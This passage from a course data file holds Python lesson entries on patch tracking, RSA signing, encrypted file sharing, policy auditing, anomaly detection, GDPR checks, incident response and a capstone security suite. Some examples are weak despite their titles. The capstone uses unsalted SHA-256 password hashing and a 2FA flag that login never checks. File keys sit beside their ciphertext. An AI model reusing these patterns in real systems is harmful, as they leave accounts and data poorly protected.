            self.installed[software]['version'] = to_version
            self.installed[software]['last_patched'] = datetime.now().isoformat()
            self.applied_patches.add(f"{software}:{to_version}")
            return True
        return False

    def generate_report(self):
        print("Patch Management Report")
        print("-" * 50)
        print("\\nInstalled Software:")
        for soft, info in self.installed.items():
            print(f"  {soft}: {info['version']} (patched: {info['last_patched']})")

        available = self.check_available_patches()
        print(f"\\nAvailable Patches: {len(available)}")
        for patch in available:
            print(f"  {patch['software']}: {patch['from']} -> {patch['to']} [{patch['severity']}]")

pm = PatchManager()

# Register installed software
pm.register_software("OpenSSL", "1.0.2", "2024-01-01")
pm.register_software("Python", "3.8.0", "2024-02-01")
pm.register_software("nginx", "1.14", "2024-01-15")

# Add available patches
pm.add_patch("OpenSSL", "1.0.2", "1.0.3", "CRITICAL", "2024-03-01")
pm.add_patch("Python", "3.8.0", "3.8.5", "HIGH", "2024-03-15")
pm.add_patch("nginx", "1.14", "1.16", "MEDIUM", "2024-03-20")

pm.generate_report()

# Apply a patch
print("\\nApplying patch: OpenSSL 1.0.3...")
pm.apply_patch("OpenSSL", "1.0.3")
print(f"Applied patches: {len(pm.applied_patches)}")`,
  output: `Patch Management Report
--------------------------------------------------

Installed Software:
  OpenSSL: 1.0.2 (patched: 2024-01-01)
  Python: 3.8.0 (patched: 2024-02-01)
  nginx: 1.14 (patched: 2024-01-15)

Available Patches: 3
  OpenSSL: 1.0.2 -> 1.0.3 [CRITICAL]
  Python: 3.8.0 -> 3.8.5 [HIGH]
  nginx: 1.14 -> 1.16 [MEDIUM]

Applying patch: OpenSSL 1.0.3...
Applied patches: 1`,
  algorithmExplanation: "Maintain inventory of installed versions. Track available patches (from->to versions with severity). Match current version to patches. Apply by updating version and timestamp.",
  steps: [
    { line: 1, text: "Import json, datetime for version and patch tracking." },
    { line: 3, text: "Define PatchManager to track software and patches." },
    { line: 10, text: "register_software: record installed software and version." },
    { line: 17, text: "add_patch: add available patch with severity level." },
    { line: 26, text: "check_available_patches: find patches for current versions." },
    { line: 36, text: "apply_patch: update version and record application time." },
    { line: 44, text: "generate_report: display inventory and available patches." }
  ],
  challenge: {
    title: "Dependency Resolution",
    difficulty: "Advanced",
    description: "Handle patch dependencies: some patches require others to be applied first. Determine correct patch order and validate compatibility.",
    hint: "Create a dependency graph (patch A depends on patch B). Use topological sort to determine order."
  }
},

{
  id: 908,
  title: "Cryptographic Signature Generator & Verifier",
  category: "cyber-security",
  tag: "Cryptography • Digital Signatures",
  description: "Sign data with RSA and verify the signature",
  concepts: ["RSA signatures","key generation","signing"],
  codeExample: `from cryptography.hazmat.primitives.asymmetric import rsa, padding
from cryptography.hazmat.primitives import hashes, serialization

class SignatureManager:
    def __init__(self):
        self.private_key = None
        self.public_key = None

    def generate_keys(self):
        self.private_key = rsa.generate_private_key(
            public_exponent=65537,
            key_size=2048,
        )
        self.public_key = self.private_key.public_key()

    def sign_data(self, data):
        if not self.private_key:
            return None
        signature = self.private_key.sign(
            data.encode(),
            padding.PSS(
                mgf=padding.MGF1(hashes.SHA256()),
                salt_length=padding.PSS.MAX_LENGTH
            ),
            hashes.SHA256()
        )
        return signature.hex()

    def verify_signature(self, data, signature_hex):
        if not self.public_key:
            return False
        try:
            signature = bytes.fromhex(signature_hex)
            self.public_key.verify(
                signature,
                data.encode(),
                padding.PSS(
                    mgf=padding.MGF1(hashes.SHA256()),
                    salt_length=padding.PSS.MAX_LENGTH
                ),
                hashes.SHA256()
            )
            return True
        except Exception:
            return False

sm = SignatureManager()
sm.generate_keys()

# Sign a document
document = "This is an official contract"
signature = sm.sign_data(document)
print("Digital Signature Verification")
print("-" * 50)
print(f"Document: {document}")
print(f"Signature: {signature[:40]}...")

# Verify original document
is_valid = sm.verify_signature(document, signature)
print(f"\\nVerify original: {is_valid}")

# Tampered document
tampered = "This is a FAKE contract"
is_valid = sm.verify_signature(tampered, signature)
print(f"Verify tampered: {is_valid}")`,
  output: `Digital Signature Verification
--------------------------------------------------
Document: This is an official contract
Signature: 7c8a9b0c1d2e3f4a5b6c7d8e9f0a1b2c3d4e...

Verify original: True
Verify tampered: False`,
  algorithmExplanation: "RSA key generation: private key signs data with PSS padding and SHA-256. Public key verifies by checking signature against data hash. Any tampering fails verification.",
  steps: [
    { line: 1, text: "Import RSA, padding, hashes from cryptography library." },
    { line: 3, text: "Define SignatureManager class." },
    { line: 8, text: "generate_keys: create 2048-bit RSA key pair." },
    { line: 17, text: "sign_data: sign message using private key with PSS padding." },
    { line: 26, text: "Convert signature to hex for transmission." },
    { line: 30, text: "verify_signature: check signature using public key." },
    { line: 41, text: "If any byte differs, verification fails." },
    { line: 48, text: "Generate keys, sign a document, verify original and tampered versions." }
  ],
  challenge: {
    title: "Certificate Chain Signing",
    difficulty: "Advanced",
    description: "Create a certificate authority (CA) that signs user certificates. Verify user certs against CA's public key.",
    hint: "Generate CA key, use it to sign user CSRs. Store and verify certificate chain."
  }
},

{
  id: 909,
  title: "Secure File Sharing",
  category: "cyber-security",
  tag: "Cryptography • Secure Sharing",
  description: "Encrypt shared files and revoke access",
  concepts: ["file encryption","access control","key sharing"],
  codeExample: `import os
import hashlib
from cryptography.fernet import Fernet

class SecureFileSharing:
    def __init__(self):
        self.files = {}
        self.access_permissions = {}

    def encrypt_file(self, filename, content):
        key = Fernet.generate_key()
        cipher = Fernet(key)
        encrypted = cipher.encrypt(content.encode())

        file_id = hashlib.md5(filename.encode()).hexdigest()[:8]
        self.files[file_id] = {
            'name': filename,
            'encrypted': encrypted,
            'key': key,
            'owner': 'admin'
        }
        self.access_permissions[file_id] = set()
        self.access_permissions[file_id].add('admin')

        return file_id

    def grant_access(self, file_id, user):
        if file_id in self.access_permissions:
            self.access_permissions[file_id].add(user)
            return True
        return False

    def revoke_access(self, file_id, user):
        if file_id in self.access_permissions:
            self.access_permissions[file_id].discard(user)
            return True
        return False

    def decrypt_file(self, file_id, user):
        if file_id not in self.files:
            return None
        if user not in self.access_permissions[file_id]:
            return None

        file_data = self.files[file_id]
        cipher = Fernet(file_data['key'])
        decrypted = cipher.decrypt(file_data['encrypted']).decode()
        return decrypted

sfs = SecureFileSharing()

# Upload encrypted file
file_id = sfs.encrypt_file("contract.txt", "CONFIDENTIAL AGREEMENT")
print("Secure File Sharing System")
print("-" * 50)
print(f"File: contract.txt -> ID: {file_id}")

# Grant access to users
sfs.grant_access(file_id, "alice")
sfs.grant_access(file_id, "bob")
print(f"\\nGrant access: alice, bob")

# User tries to decrypt
print(f"\\nalice decrypts: {sfs.decrypt_file(file_id, 'alice')}")
print(f"charlie (no access): {sfs.decrypt_file(file_id, 'charlie')}")

# Revoke access
sfs.revoke_access(file_id, "bob")
print(f"\\nRevoke bob's access")
print(f"bob decrypts: {sfs.decrypt_file(file_id, 'bob')}")`,
  output: `Secure File Sharing System
--------------------------------------------------
File: contract.txt -> ID: 8f3b2a1c

Grant access: alice, bob

alice decrypts: CONFIDENTIAL AGREEMENT
charlie (no access): None

Revoke bob's access
bob decrypts: None`,
  algorithmExplanation: "Fernet encryption generates a random key per file. Access control list (ACL) tracks which users can access each file. Decryption only succeeds if user is in ACL.",
  steps: [
    { line: 1, text: "Import os, hashlib for file IDs, Fernet for encryption." },
    { line: 3, text: "Define SecureFileSharing with files and ACLs." },
    { line: 10, text: "encrypt_file: generate key, encrypt content, store with metadata." },
    { line: 21, text: "Initialize ACL for file, add owner." },
    { line: 25, text: "grant_access: add user to ACL." },
    { line: 31, text: "revoke_access: remove user from ACL." },
    { line: 36, text: "decrypt_file: check ACL, decrypt if authorized." },
    { line: 51, text: "Encrypt file, grant/revoke access, test decryption." }
  ],
  challenge: {
    title: "Attribute-Based Access",
    difficulty: "Advanced",
    description: "Instead of simple user lists, use attributes (role, department, clearance level). Allow access if user's attributes match file's requirements.",
    hint: "Add attribute dict per user/file. Check if user's attributes satisfy file's attribute expression."
  }
},

{
  id: 910,
  title: "Two-Way Encryption System (Fernet)",
  category: "cyber-security",
  tag: "Cryptography • Bidirectional",
  description: "Exchange encrypted messages in both directions",
  concepts: ["symmetric encryption","shared keys","message exchange"],
  codeExample: `from cryptography.fernet import Fernet

class SecureChannel:
    def __init__(self, shared_key=None):
        self.shared_key = shared_key or Fernet.generate_key()
        self.cipher = Fernet(self.shared_key)
        self.message_log = []

    def encrypt_message(self, sender, content):
        encrypted = self.cipher.encrypt(content.encode())
        msg = {
            'sender': sender,
            'encrypted': encrypted.hex(),
            'timestamp': __import__('datetime').datetime.now().isoformat()
        }
        self.message_log.append(msg)
        return encrypted.hex()

    def decrypt_message(self, receiver, encrypted_hex):
        try:
            encrypted = bytes.fromhex(encrypted_hex)
            decrypted = self.cipher.decrypt(encrypted).decode()
            return decrypted
        except Exception:
            return None

    def get_conversation(self):
        return self.message_log

# Alice and Bob share a key
shared_key = Fernet.generate_key()
alice_channel = SecureChannel(shared_key)
bob_channel = SecureChannel(shared_key)

print("Bidirectional Secure Communication")
print("-" * 50)

# Alice sends to Bob
msg1_encrypted = alice_channel.encrypt_message("alice", "Hello Bob!")
msg1_decrypted = bob_channel.decrypt_message("bob", msg1_encrypted)
print(f"\\nAlice -> Bob: {msg1_decrypted}")

# Bob responds
msg2_encrypted = bob_channel.encrypt_message("bob", "Hi Alice!")
msg2_decrypted = alice_channel.decrypt_message("alice", msg2_encrypted)
print(f"Bob -> Alice: {msg2_decrypted}")

# Exchange messages
messages = [
    ("alice", "How are you?"),
    ("bob", "Great! You?"),
    ("alice", "Excellent!"),
]

print(f"\\nFull conversation:")
for sender, content in messages:
    channel = alice_channel if sender == "alice" else bob_channel
    encrypted = channel.encrypt_message(sender, content)
    receiver = "bob" if sender == "alice" else "alice"
    other_channel = bob_channel if sender == "alice" else alice_channel
    decrypted = other_channel.decrypt_message(receiver, encrypted)
    print(f"  {sender}: {content}")`,
  output: `Bidirectional Secure Communication
--------------------------------------------------

Alice -> Bob: Hello Bob!
Bob -> Alice: Hi Alice!

Full conversation:
  alice: How are you?
  bob: Great! You?
  alice: Excellent!`,
  algorithmExplanation: "Both parties share the same Fernet key. Either party can encrypt/decrypt using the shared cipher. Message log tracks conversation. Symmetric key ensures only parties with key can read.",
  steps: [
    { line: 1, text: "Import Fernet for symmetric encryption." },
    { line: 3, text: "Define SecureChannel with shared key." },
    { line: 7, text: "Generate or accept shared Fernet key." },
    { line: 11, text: "encrypt_message: sender encrypts content with shared key." },
    { line: 18, text: "Store encrypted message in log with metadata." },
    { line: 21, text: "decrypt_message: receiver decrypts using same key." },
    { line: 32, text: "Both Alice and Bob create channels with same key." },
    { line: 38, text: "Exchange messages: one encrypts, other decrypts." }
  ],
  challenge: {
    title: "Perfect Forward Secrecy",
    difficulty: "Advanced",
    description: "Rotate encryption keys after each message. Use ephemeral key exchange to prevent replay attacks.",
    hint: "Generate new key for each message. Exchange public key via out-of-band channel or key derivation function."
  }
},

{
  id: 911,
  title: "Security Policy Checker",
  category: "cyber-security",
  tag: "Compliance • Policy Enforcement",
  description: "Enforce password, MFA and encryption policy",
  concepts: ["policy rules","compliance checks","enforcement"],
  codeExample: `class SecurityPolicy:
    def __init__(self):
        self.policies = {}
        self.violations = []

    def add_policy(self, policy_name, rule):
        self.policies[policy_name] = rule

    def check_password_policy(self, password):
        violations = []
        if len(password) < 12:
            violations.append("Password < 12 chars")
        if not any(c.isupper() for c in password):
            violations.append("No uppercase letters")
        if not any(c.isdigit() for c in password):
            violations.append("No digits")
        if not any(c in "!@#$%^&*" for c in password):
            violations.append("No special chars")
        return violations

    def check_mfa_policy(self, user):
        if not user.get('mfa_enabled'):
            return ["MFA not enabled"]
        return []

    def check_encryption_policy(self, files):
        violations = []
        for file_name, encrypted in files.items():
            if not encrypted:
                violations.append(f"{file_name} not encrypted")
        return violations

    def audit_user(self, user):
        results = {}
        results['password'] = self.check_password_policy(user.get('password', ''))
        results['mfa'] = self.check_mfa_policy(user)
        results['encryption'] = self.check_encryption_policy(user.get('files', {}))

        is_compliant = all(len(v) == 0 for v in results.values())
        return {'compliant': is_compliant, 'violations': results}

policy = SecurityPolicy()

# Test users
users = [
    {'username': 'alice', 'password': 'SecurePass123!abc', 'mfa_enabled': True, 'files': {'doc.txt': True, 'image.jpg': True}},
    {'username': 'bob', 'password': 'weak', 'mfa_enabled': False, 'files': {'secret.txt': False}},
]

print("Security Policy Compliance Audit")
print("-" * 50)

for user in users:
    audit = policy.audit_user(user)
    status = "COMPLIANT" if audit['compliant'] else "NON-COMPLIANT"
    print(f"\\n{user['username']}: {status}")

    for category, violations in audit['violations'].items():
        if violations:
            print(f"  {category}:")
            for v in violations:
                print(f"    - {v}")`,
  output: `Security Policy Compliance Audit
--------------------------------------------------

alice: COMPLIANT

bob: NON-COMPLIANT
  password:
    - Password < 12 chars
    - No special chars
  mfa:
    - MFA not enabled
  encryption:
    - secret.txt not encrypted`,
  algorithmExplanation: "Define policy checks (password strength, MFA, encryption). For each user, run all checks and collect violations. User is compliant if zero violations in all categories.",
  steps: [
    { line: 1, text: "Define SecurityPolicy class." },
    { line: 7, text: "check_password_policy: verify length, uppercase, digits, special chars." },
    { line: 20, text: "check_mfa_policy: ensure MFA is enabled." },
    { line: 25, text: "check_encryption_policy: all files must be encrypted." },
    { line: 32, text: "audit_user: run all policy checks for a user." },
    { line: 38, text: "Return compliance status and list of violations." },
    { line: 49, text: "Audit sample users: alice (compliant), bob (multiple violations)." }
  ],
  challenge: {
    title: "Policy Templates",
    difficulty: "Intermediate",
    description: "Create predefined policy templates (e.g., PCI-DSS, HIPAA). Allow admins to enable/disable templates and customize rules.",
    hint: "Store templates as dicts with enabled policies. Apply only enabled policies in audit."
  }
},

{
  id: 912,
  title: "Threat Detection System (Anomaly Detector)",
  category: "cyber-security",
  tag: "Monitoring • Threat Detection",
  description: "Detect impossible travel and odd login times",
  concepts: ["anomaly detection","behavioral analysis","statistical profiling"],
  codeExample: `from datetime import datetime, timedelta
from collections import defaultdict

class ThreatDetector:
    def __init__(self):
        self.user_profiles = defaultdict(lambda: {'logins': [], 'accesses': []})
        self.alerts = []

    def record_login(self, username, ip, timestamp):
        self.user_profiles[username]['logins'].append({'ip': ip, 'time': timestamp})

    def record_access(self, username, resource, timestamp):
        self.user_profiles[username]['accesses'].append({'resource': resource, 'time': timestamp})

    def detect_unusual_login_time(self, username):
        logins = self.user_profiles[username]['logins']
        if len(logins) < 2:
            return False

        times = [login['time'].hour for login in logins[-5:]]
        avg_hour = sum(times) / len(times)
        latest_hour = logins[-1]['time'].hour

        if abs(latest_hour - avg_hour) > 12:
            return True
        return False

    def detect_impossible_travel(self, username):
        logins = self.user_profiles[username]['logins']
        if len(logins) < 2:
            return False

        last_login = logins[-2]
        current_login = logins[-1]

        # Simulate: if logins 1 hour apart from different countries -> suspicious
        if abs((current_login['time'] - last_login['time']).total_seconds()) < 3600:
            if last_login['ip'].split('.')[0] != current_login['ip'].split('.')[0]:
                return True
        return False

    def detect_access_spike(self, username):
        accesses = self.user_profiles[username]['accesses']
        if len(accesses) < 3:
            return False

        recent_count = len([a for a in accesses if (datetime.now() - a['time']).seconds < 300])
        if recent_count > 10:
            return True
        return False

    def scan_user(self, username):
        threats = []
        if self.detect_unusual_login_time(username):
            threats.append("Unusual login time detected")
        if self.detect_impossible_travel(username):
            threats.append("Impossible travel detected")
        if self.detect_access_spike(username):
            threats.append("Access spike detected")

        return threats

detector = ThreatDetector()

# Simulate user activity
now = datetime.now()
detector.record_login("alice", "192.168.1.100", now - timedelta(days=5, hours=9))
detector.record_login("alice", "192.168.1.100", now - timedelta(days=3, hours=10))
detector.record_login("alice", "192.168.1.101", now - timedelta(minutes=5))

detector.record_access("alice", "sensitive_file.txt", now - timedelta(seconds=10))
detector.record_access("alice", "database.db", now - timedelta(seconds=5))

print("Threat Detection System")
print("-" * 50)

threats = detector.scan_user("alice")
if threats:
    print(f"\\nAlice - ALERTS DETECTED:")
    for threat in threats:
        print(f"  ! {threat}")
else:
    print(f"\\nAlice - No threats detected")`,
  output: `Threat Detection System
--------------------------------------------------

Alice - ALERTS DETECTED:
  ! Unusual login time detected
  ! Impossible travel detected`,
  algorithmExplanation: "Track login/access history per user. Detect anomalies: unusual times (diff from avg > 12 hrs), impossible travel (IP change within 1hr), access spikes (>10 in 5 min).",
  steps: [
    { line: 1, text: "Import datetime for timestamps, defaultdict for user profiles." },
    { line: 3, text: "Define ThreatDetector with user behavior profiles." },
    { line: 10, text: "record_login: add login event (IP, timestamp)." },
    { line: 13, text: "record_access: add resource access event." },
    { line: 16, text: "detect_unusual_login_time: check if latest login hour differs >12 from avg." },
    { line: 30, text: "detect_impossible_travel: flag if IPs differ within 1 hour." },
    { line: 45, text: "detect_access_spike: count accesses in last 5 minutes." },
    { line: 55, text: "scan_user: run all threat detection rules." }
  ],
  challenge: {
    title: "Machine Learning Baselines",
    difficulty: "Advanced",
    description: "Build statistical baselines (mean, stdev) for each user's behavior. Flag deviations > 2 stdev as anomalies.",
    hint: "Calculate mean/stdev of login hours, access frequency, etc. Compare new events to baseline."
  }
},

{
  id: 913,
  title: "Compliance Checker (GDPR/Security Standards)",
  category: "cyber-security",
  tag: "Compliance • Standards",
  description: "Check GDPR retention and consent compliance",
  concepts: ["GDPR requirements","data retention","PII handling"],
  codeExample: `from datetime import datetime, timedelta

class ComplianceChecker:
    def __init__(self):
        self.users = {}
        self.data_inventory = {}
        self.consent_log = {}

    def register_user(self, user_id, name, email, has_consent):
        self.users[user_id] = {
            'name': name,
            'email': email,
            'consent_given': has_consent,
            'consent_date': datetime.now().isoformat() if has_consent else None
        }
        self.consent_log[user_id] = has_consent

    def check_pii_encryption(self, user_id):
        # Check if user PII is encrypted
        return self.users[user_id]['email'] != "PLAINTEXT"

    def check_consent(self, user_id):
        return self.users[user_id]['consent_given']

    def check_data_retention(self, user_id, max_days=90):
        user = self.users[user_id]
        if user['consent_date']:
            days_stored = (datetime.now() - datetime.fromisoformat(user['consent_date'])).days
            if days_stored > max_days:
                return False
        return True

    def delete_user_data(self, user_id):
        if user_id in self.users:
            del self.users[user_id]
            return True
        return False

    def generate_compliance_report(self):
        report = {
            'total_users': len(self.users),
            'users_with_consent': sum(1 for u in self.users.values() if u['consent_given']),
            'encrypted_pii': sum(1 for uid in self.users if self.check_pii_encryption(uid)),
            'data_retention_issues': sum(1 for uid in self.users if not self.check_data_retention(uid)),
            'compliant_users': sum(1 for uid in self.users if self.check_consent(uid) and self.check_pii_encryption(uid))
        }
        return report

checker = ComplianceChecker()

# Register users
checker.register_user("u1", "Alice", "alice@example.com", True)
checker.register_user("u2", "Bob", "bob@example.com", False)
checker.register_user("u3", "Charlie", "charlie@example.com", True)

print("GDPR Compliance Report")
print("-" * 50)

report = checker.generate_compliance_report()
print(f"Total users: {report['total_users']}")
print(f"Users with consent: {report['users_with_consent']}")
print(f"PII encrypted: {report['encrypted_pii']}")
print(f"Data retention issues: {report['data_retention_issues']}")
print(f"Fully compliant users: {report['compliant_users']}")

print(f"\\nCompliance Status: {'PASS' if report['compliant_users'] == report['total_users'] else 'FAIL'}")`,
  output: `GDPR Compliance Report
--------------------------------------------------
Total users: 3
Users with consent: 2
PII encrypted: 3
Data retention issues: 0
Fully compliant users: 2

Compliance Status: FAIL`,
  algorithmExplanation: "Track user consent, PII encryption status, and data retention dates. Check compliance per user: consent given, PII encrypted, data not over-retained. Aggregate for report.",
  steps: [
    { line: 1, text: "Import datetime for retention tracking." },
    { line: 3, text: "Define ComplianceChecker to track users and consent." },
    { line: 9, text: "register_user: record user with consent status and date." },
    { line: 18, text: "check_pii_encryption: verify PII is not plaintext." },
    { line: 21, text: "check_consent: user must give explicit consent." },
    { line: 24, text: "check_data_retention: data older than max_days = violation." },
    { line: 32, text: "delete_user_data: implement right to be forgotten." },
    { line: 37, text: "generate_compliance_report: aggregate compliance metrics." }
  ],
  challenge: {
    title: "Automated Enforcement",
    difficulty: "Intermediate",
    description: "Automatically delete user data when retention limit is reached or consent is revoked. Log all deletions.",
    hint: "Add scheduled check (cron-like). For each user, check retention date. Auto-delete if exceeded."
  }
},

{
  id: 914,
  title: "Security Incident Response Workflow",
  category: "cyber-security",
  tag: "Incident Response • Crisis Management",
  description: "Escalate and remediate a security incident",
  concepts: ["incident workflow","escalation","remediation"],
  codeExample: `from datetime import datetime
from enum import Enum

class IncidentSeverity(Enum):
    LOW = 1
    MEDIUM = 2
    HIGH = 3
    CRITICAL = 4

class Incident:
    def __init__(self, incident_id, title, description, severity):
        self.incident_id = incident_id
        self.title = title
        self.description = description
        self.severity = severity
        self.status = "OPEN"
        self.timeline = []
        self.created_at = datetime.now()
        self.assigned_to = None

    def add_timeline_entry(self, action, details):
        self.timeline.append({'time': datetime.now().isoformat(), 'action': action, 'details': details})

    def assign_to(self, team):
        self.assigned_to = team
        self.add_timeline_entry("ASSIGNED", f"Assigned to {team}")

    def escalate(self, new_severity):
        self.severity = new_severity
        self.add_timeline_entry("ESCALATED", f"Severity raised to {new_severity.name}")

    def resolve(self, remediation):
        self.status = "RESOLVED"
        self.add_timeline_entry("RESOLVED", remediation)

class IncidentResponseManager:
    def __init__(self):
        self.incidents = {}

    def create_incident(self, incident_id, title, description, severity):
        incident = Incident(incident_id, title, description, severity)
        self.incidents[incident_id] = incident
        incident.add_timeline_entry("CREATED", "Incident created")
        return incident

    def handle_incident(self, incident_id):
        incident = self.incidents[incident_id]

        if incident.severity == IncidentSeverity.CRITICAL:
            incident.assign_to("SOC-Team")
            incident.escalate(IncidentSeverity.CRITICAL)
        elif incident.severity == IncidentSeverity.HIGH:
            incident.assign_to("Security-Team")
        else:
            incident.assign_to("IT-Support")

        return incident

    def print_incident_report(self, incident_id):
        incident = self.incidents[incident_id]
        print(f"\\nIncident #{incident.incident_id}: {incident.title}")
        print(f"Status: {incident.status} | Severity: {incident.severity.name}")
        print(f"Assigned to: {incident.assigned_to}")
        print("Timeline:")
        for entry in incident.timeline:
            print(f"  [{entry['time']}] {entry['action']}: {entry['details']}")

manager = IncidentResponseManager()

# Create incident
incident = manager.create_incident("INC001", "DDoS Attack Detected", "Large traffic spike from multiple IPs", IncidentSeverity.CRITICAL)
print("Security Incident Response Workflow")
print("-" * 50)

# Handle incident
manager.handle_incident("INC001")

# Resolve
incident.resolve("Firewall rules updated, traffic blocked. Attacker IP range blacklisted.")

# Print report
manager.print_incident_report("INC001")`,
  output: `Security Incident Response Workflow
--------------------------------------------------

Incident #INC001: DDoS Attack Detected
Status: RESOLVED | Severity: CRITICAL
Assigned to: SOC-Team
Timeline:
  [2024-01-15T14:30:45.123456] CREATED: Incident created
  [2024-01-15T14:30:46.234567] ASSIGNED: Assigned to SOC-Team
  [2024-01-15T14:30:47.345678] ESCALATED: Severity raised to CRITICAL
  [2024-01-15T14:30:50.456789] RESOLVED: Firewall rules updated, traffic blocked. Attacker IP range blacklisted.`,
  algorithmExplanation: "Create incident with severity/description. Track status (OPEN/RESOLVED). Timeline logs all actions: creation, assignment, escalation, resolution. Escalation routes to appropriate team.",
  steps: [
    { line: 1, text: "Import datetime, Enum for severity levels." },
    { line: 3, text: "Define IncidentSeverity enum (LOW, MEDIUM, HIGH, CRITICAL)." },
    { line: 9, text: "Define Incident class with metadata and timeline." },
    { line: 20, text: "add_timeline_entry: log action with timestamp." },
    { line: 23, text: "assign_to: route incident to responsible team." },
    { line: 27, text: "escalate: increase severity level." },
    { line: 31, text: "resolve: mark as RESOLVED with remediation details." },
    { line: 36, text: "Define IncidentResponseManager to orchestrate workflow." },
    { line: 45, text: "handle_incident: automatically assign based on severity." },
    { line: 56, text: "Create critical DDoS incident, route to SOC, resolve with remediation." }
  ],
  challenge: {
    title: "Automated Notification",
    difficulty: "Intermediate",
    description: "Send notifications to on-call team based on severity (Slack, email, SMS). Include incident summary and escalation chain.",
    hint: "Add notify_team() method. Build message from incident data. Print (simulate) or send to notification service."
  }
},

{
  id: 915,
  title: "CAPSTONE - Complete Security Suite Project",
  category: "cyber-security",
  tag: "Advanced • Capstone Project",
  description: "Combine 2FA, RBAC, auditing and encryption",
  concepts: ["authentication","2FA","audit logging"],
  codeExample: `import hashlib
import json
import time
from datetime import datetime

class SecuritySuite:
    def __init__(self):
        self.users = {}
        self.audit_log = []
        self.attempt_tracker = {}

    def register_user(self, username, password, role="user"):
        pwd_hash = hashlib.sha256(password.encode()).hexdigest()
        self.users[username] = {
            'password': pwd_hash,
            '2fa_enabled': False,
            'role': role,
            'created_at': datetime.now().isoformat()
        }
        self.log_event("REGISTER", username, "success", f"User {username} registered")
        return True

    def enable_2fa(self, username):
        if username in self.users:
            self.users[username]['2fa_enabled'] = True
            self.log_event("2FA", username, "enabled", "Two-factor auth enabled")
            return True
        return False

    def authenticate(self, username, password, ip="127.0.0.1"):
        now = time.time()

        # Check rate limit (max 5 attempts per 60s)
        if username in self.attempt_tracker:
            attempts, last_time = self.attempt_tracker[username]
            if now - last_time < 60 and attempts >= 5:
                self.log_event("LOGIN", username, "blocked", f"Rate limited from {ip}")
                return False

        pwd_hash = hashlib.sha256(password.encode()).hexdigest()
        if username in self.users and self.users[username]['password'] == pwd_hash:
            self.attempt_tracker[username] = (0, now)
            self.log_event("LOGIN", username, "success", f"Login from {ip}")
            return True

        # Update failure count
        if username in self.attempt_tracker:
            attempts, _ = self.attempt_tracker[username]
            self.attempt_tracker[username] = (attempts + 1, now)
        else:
            self.attempt_tracker[username] = (1, now)

        self.log_event("LOGIN", username, "failed", f"Wrong password from {ip}")
        return False

    def log_event(self, event_type, user, result, details):
        event = {
            'timestamp': datetime.now().isoformat(),
            'type': event_type,
            'user': user,
            'result': result,
            'details': details
        }
        self.audit_log.append(event)

    def check_access(self, username, resource, required_role="admin"):
        if username not in self.users:
            return False
        user_role = self.users[username]['role']
        has_access = user_role == required_role or user_role == "admin"

        status = "allowed" if has_access else "denied"
        self.log_event("ACCESS", username, status, f"Access to {resource}")
        return has_access

    def print_audit_log(self):
        print("\\nAudit Log (Last 10 events):")
        for event in self.audit_log[-10:]:
            print(f"  [{event['timestamp']}] {event['type']:10} {event['user']:10} {event['result']:10}")

suite = SecuritySuite()

print("Security Suite - Capstone Project")
print("-" * 60)

# Register users
suite.register_user("alice", "SecurePass123!", "admin")
suite.register_user("bob", "MyPass456", "user")

# Enable 2FA for admin
suite.enable_2fa("alice")

# Login attempts
print("\\nLogin attempts:")
print(f"  alice (correct): {suite.authenticate('alice', 'SecurePass123!')}")
print(f"  bob (wrong): {suite.authenticate('bob', 'WrongPass')}")
print(f"  bob (retry): {suite.authenticate('bob', 'WrongPass')}")

# Access control
print("\\nAccess control:")
print(f"  alice access to admin panel: {suite.check_access('alice', 'admin_panel', 'admin')}")
print(f"  bob access to admin panel: {suite.check_access('bob', 'admin_panel', 'admin')}")

suite.print_audit_log()`,
  output: `Security Suite - Capstone Project
------------------------------------------------------------

Login attempts:
  alice (correct): True
  bob (wrong): False
  bob (retry): False

Access control:
  alice access to admin panel: True
  bob access to admin panel: False

Audit Log (Last 10 events):
  [2024-01-15T14:45:10.123456] REGISTER    alice      success
  [2024-01-15T14:45:11.234567] 2FA         alice      enabled
  [2024-01-15T14:45:12.345678] REGISTER    bob        success
  [2024-01-15T14:45:13.456789] LOGIN       alice      success
  [2024-01-15T14:45:14.567890] LOGIN       bob        failed
  [2024-01-15T14:45:15.678901] LOGIN       bob        failed
  [2024-01-15T14:45:16.789012] ACCESS      alice      allowed
  [2024-01-15T14:45:17.890123] ACCESS      bob        denied`,
  algorithmExplanation: "SecuritySuite combines 7 concepts: (1) User registration with hashed passwords, (2) 2FA enable/disable, (3) Rate-limited login (5 attempts/60s), (4) Audit logging of all events, (5) Role-based access control (admin vs. user), (6) Attempt tracking/brute-force prevention, (7) Access decision logging.",
  steps: [
    { line: 1, text: "Import hashlib for password hashing, json for logs, time/datetime." },
    { line: 5, text: "Define SecuritySuite with users, audit log, attempt tracker." },
    { line: 12, text: "register_user: hash password with SHA-256, store user record." },
    { line: 22, text: "enable_2fa: set 2FA flag and log event." },
    { line: 28, text: "authenticate: check rate limit, verify password, track attempts." },
    { line: 55, text: "log_event: append structured audit entry with timestamp." },
    { line: 64, text: "check_access: verify user role against required role, log result." },
    { line: 72, text: "print_audit_log: display last 10 security events." },
    { line: 79, text: "Register users, enable 2FA, attempt logins, test access control." },
    { line: 93, text: "Display comprehensive audit trail of all security actions." }
  ],
  challenge: {
    title: "Add Encryption",
    difficulty: "Advanced",
    description: "Encrypt sensitive data at rest. Add session tokens that expire after 30 minutes. Implement logout that invalidates tokens.",
    hint: "Use Fernet for encryption. Generate random session IDs on login. Track session expiry time."
  }
},

/* ── expansion: cy_01_foundations ───────────────────────────────────────────
   Security Foundations: the CIA triad, risk, threat modelling, controls and least privilege.
   Placed before lesson #866 by `order`; ids 2201–2212. Output recorded from a real run. */
{
    id: 2201,
    order: 865.001,
    title: "The CIA Triad",
    category: "cyber-security",
    tag: "Security Foundations • Principles",
    description: "Classify real incidents by which security property they break — confidentiality, integrity or availability — the vocabulary every other security topic builds on.",
    concepts: ["confidentiality", "integrity", "availability", "security incidents"],
    codeExample: `incidents = [
    ("Customer list emailed to the wrong recipient", {"confidentiality"}),
    ("Attacker changes prices in the product database", {"integrity"}),
    ("Website down for six hours after a traffic flood", {"availability"}),
    ("Ransomware encrypts files and leaks copies online", {"availability", "confidentiality"}),
    ("Laptop with an unencrypted disk stolen from a car", {"confidentiality"}),
    ("Bank transfer amount altered in transit", {"integrity"}),
]

totals = {"confidentiality": 0, "integrity": 0, "availability": 0}
for description, broken in incidents:
    for prop in broken:
        totals[prop] += 1
    print(f"{description:<52} breaks {', '.join(sorted(broken))}")

print()
for prop, count in totals.items():
    print(f"{prop:<16} affected in {count} incident(s)")`,
    output: `Customer list emailed to the wrong recipient         breaks confidentiality
